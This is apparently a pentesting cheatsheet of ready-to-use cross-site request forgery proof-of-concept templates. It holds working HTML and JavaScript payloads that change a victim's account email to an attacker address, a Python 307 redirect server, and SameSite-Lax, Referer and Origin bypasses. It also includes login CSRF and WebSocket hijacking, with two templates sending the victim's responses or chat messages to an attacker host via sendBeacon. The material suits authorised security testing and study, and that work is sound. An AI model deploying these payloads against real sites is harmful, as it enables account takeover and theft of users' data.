# PoC Templates & Cheatsheet

Copy-paste, fill the `‹placeholders›`, host on **your own** domain, and test against
**your own** logged-in test account first. Each template notes the content-type it
produces and whether it triggers a CORS preflight (preflight = usually blocked
cross-site unless the server answers it). Burp strips cookies from PoCs because the
victim's browser adds them automatically.

Legend: `‹…›` replace · ⚑ gotcha · ★ go-to.

---

## 1. Auto-submitting form (POST, urlencoded) ★

Simple request · no preflight · content-type `application/x-www-form-urlencoded`.

```html
<!DOCTYPE html><html><body>
<form id="f" action="https://‹target›/account/email" method="POST">
  <input type="hidden" name="email" value="‹attacker›@evil.test">
  <!-- add every required field as a hidden input -->
</form>
<script>document.getElementById('f').submit();</script>
</body></html>
```
⚑ Needs the session cookie to ride cross-site → works if `SameSite=None`, or if in
the Lax+POST window (`05` §2). For Lax, prefer GET/override (#6).

## 2. GET / image beacon ★

No JS, embeddable in email/comment HTML. Content-type n/a.

```html
<img src="https://‹target›/account/email?email=‹attacker›@evil.test">
```
⚑ An `<img>` is a **subresource**, so a **Lax** cookie is **not** sent — only
`SameSite=None`. For Lax, use a top-level navigation (#6).

## 3. Top-level navigation (GET) — beats SameSite=Lax ★

```html
<script>location="https://‹target›/account/email?email=‹attacker›@evil.test";</script>
<!-- or: <meta http-equiv="refresh" content="0;url=https://‹target›/...?email=..."> -->
<!-- or: <a id=a href="https://‹target›/...">x</a><script>a.click()</script> -->
```

## 4. `fetch()` with credentials

```html
<script>
fetch('https://‹target›/account/email', {
  method:'POST', credentials:'include', mode:'no-cors',
  headers:{'Content-Type':'application/x-www-form-urlencoded'},
  body:'email=‹attacker›@evil.test'
});
</script>
```
⚑ `mode:'no-cors'` → request sends but response is opaque (fine for blind). Setting a
non-simple content-type (e.g. `application/json`) here would **preflight** and likely
fail (`06`).

## 5. `XMLHttpRequest` with `withCredentials`

```html
<script>
var x=new XMLHttpRequest();
x.open('POST','https://‹target›/account/email',true);
x.withCredentials=true;
x.setRequestHeader('Content-Type','application/x-www-form-urlencoded');
x.send('email=‹attacker›@evil.test');
</script>
```

## 6. SameSite-Lax bypass via method override (GET form) ★

```html
<form id="f" action="https://‹target›/account/email?_method=POST" method="GET">
  <input type="hidden" name="email" value="‹attacker›@evil.test">
</form>
<script>f.submit();</script>
```
⚑ GET form → fields go in the **query string**; the override (`_method`,
`X-HTTP-Method-Override`) must reach a handler that reads them there. Frameworks:
Symfony/Laravel/Rails `_method`.

## 7. JSON via `text/plain` enctype ★

Simple request · no preflight · content-type `text/plain`.

```html
<form id="f" action="https://‹target›/api/profile" method="POST" enctype="text/plain">
  <input name='{"email":"‹attacker›@evil.test","pad":"' value='"}'>
</form>
<script>f.submit();</script>
```
Body sent → `{"email":"‹attacker›@evil.test","pad":"="}` (the `=` lands in the
throwaway `pad` key). Works if the server parses `text/plain` as JSON (`06` §1).

## 8. JSON via `no-cors` fetch (raw body)

```html
<script>
fetch('https://‹target›/api/profile', {
  method:'POST', credentials:'include', mode:'no-cors',
  headers:{'Content-Type':'text/plain'},          // stays a simple request
  body:'{"email":"‹attacker›@evil.test"}'
});
</script>
```

## 9. `sendBeacon` (typed Blob, survives unload)

```html
<script>
navigator.sendBeacon('https://‹target›/api/profile',
  new Blob(['{"email":"‹attacker›@evil.test"}'], {type:'text/plain'}));
</script>
```

## 10. Multipart form (and scripted file upload)

```html
<!-- static multipart -->
<form id="f" action="https://‹target›/api/upload" method="POST" enctype="multipart/form-data">
  <input name="meta" value='{"role":"admin"}'>
</form><script>f.submit();</script>
```
```html
<!-- scripted file part via FormData (simple request) -->
<script>
var fd=new FormData();
fd.append('file', new Blob(['<svg onload=alert(1)>'],{type:'image/svg+xml'}), 'x.svg');
fd.append('field','value');
fetch('https://‹target›/api/upload',{method:'POST',credentials:'include',mode:'no-cors',body:fd});
</script>
```

## 11. 307 redirect — preserve method + body cross-origin

Attacker server (any language) must answer the bounce with 307 + `Location`:
```
HTTP/1.1 307 Temporary Redirect
Location: https://‹target›/api/profile
```
Minimal server:
```python
# python3 -I bounce.py   (your infra; serves 307 to the target)
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_POST(self):
        self.send_response(307)
        self.send_header('Location','https://‹target›/api/profile')
        self.end_headers()
HTTPServer(('0.0.0.0',8080), H).serve_forever()
```
Trigger page:
```html
<script>
fetch('https://‹attacker-host›/bounce', {method:'POST', credentials:'include',
  mode:'no-cors', headers:{'Content-Type':'text/plain'},
  body:'{"email":"‹attacker›@evil.test"}'});
</script>
```
⚑ 307 preserves the **method and body** you already had; it does **not** upgrade a
simple content-type to `application/json` (`06` §6).

## 12. Hidden iframe host (keeps the lure page visible)

```html
<iframe style="display:none" name="sink"></iframe>
<form target="sink" id="f" action="https://‹target›/action" method="POST">
  <input type="hidden" name="x" value="1"></form>
<script>f.submit();</script>
```

## 13. `Origin: null` via sandboxed iframe (Referer/Origin bypass)

```html
<iframe sandbox="allow-forms allow-scripts" srcdoc='
  <form id=f action="https://‹target›/action" method="POST">
    <input name=x value=1></form>
  <script>f.submit()<\/script>'></iframe>
```
⚑ Omit `allow-same-origin` to keep `Origin: null` (`07` §5).

## 14. Suppress Referer (header-present-only defenses)

Put in the `<head>` of any PoC above:
```html
<meta name="referrer" content="no-referrer">
```
Or serve the page with `Referrer-Policy: no-referrer`. For the substring-allowlist
bypass (`07` §3), instead serve with `Referrer-Policy: unsafe-url` and use
`https://‹attacker-host›/csrf.html?‹target›.com`.

## 15. CORS-enabled CSRF (perform + read token)

Only when ACAO reflects your origin + ACAC true (`06` §9):
```html
<script>
fetch('https://‹target›/api/profile',{method:'POST',credentials:'include',
  headers:{'Content-Type':'application/json'},
  body:'{"email":"‹attacker›@evil.test"}'})
 .then(r=>r.text()).then(t=>navigator.sendBeacon('https://‹attacker-host›/log',t));
</script>
```

## 16. CSWSH (WebSocket handshake CSRF)

```html
<script>
var ws=new WebSocket('wss://‹target›/chat');            // cookies auto-attached
ws.onopen=()=>ws.send('{"cmd":"readMessages"}');
ws.onmessage=e=>navigator.sendBeacon('https://‹attacker-host›/log', e.data);
</script>
```

## 17. Login CSRF

```html
<form id="f" action="https://‹target›/login" method="POST">
  <input type="hidden" name="username" value="‹attacker-account›">
  <input type="hidden" name="password" value="‹attacker-password›">
</form><script>f.submit();</script>
```

## 18. Lax+POST window (force fresh cookie, then POST)

```html
<!-- 1: (re)issue the session cookie by loading a target page -->
<iframe src="https://‹target›/" onload="this.onload=null;document.getElementById('f').submit()"></iframe>
<!-- 2: top-level POST inside the ~2-min window -->
<form id="f" action="https://‹target›/account/email" method="POST">
  <input type="hidden" name="email" value="‹attacker›@evil.test"></form>
```
⚑ Only for cookies that are Lax **by default** (no explicit attribute); verify in a
current browser (`05` §2).

---

## Burp "Generate CSRF PoC" (fastest path)

1. In Proxy/Repeater, right-click the state-changing request →
   **Engagement tools → Generate CSRF PoC** (Burp Suite Professional).
2. Burp emits an auto-submitting HTML form (omitting cookies). Toggle **"include
   auto-submit script"**; for JSON/odd bodies use the options to switch to a
   `fetch`/XHR PoC.
3. Click **Copy HTML** / **Test in browser**. Verify in a browser **logged into the
   target as your test victim** — a 200 is not proof; confirm the actual state
   change. (`10`)

## One-line content-type/SameSite picker

| Situation | Template |
|---|---|
| POST form, cookie `None`/Lax+POST | #1 |
| GET action, Lax | #3 (nav) / #2 (if `None`) |
| POST action, Lax, framework override | #6 |
| JSON, parses text/plain | #7 / #8 |
| JSON, strict + CORS reflects origin | #15 |
| fire on unload | #9 |
| multipart / file | #10 |
| preserve POST body to POST-only endpoint | #11 |
| Referer/Origin absent-trusts | #13 / #14 |
| WebSocket handshake unprotected | #16 |
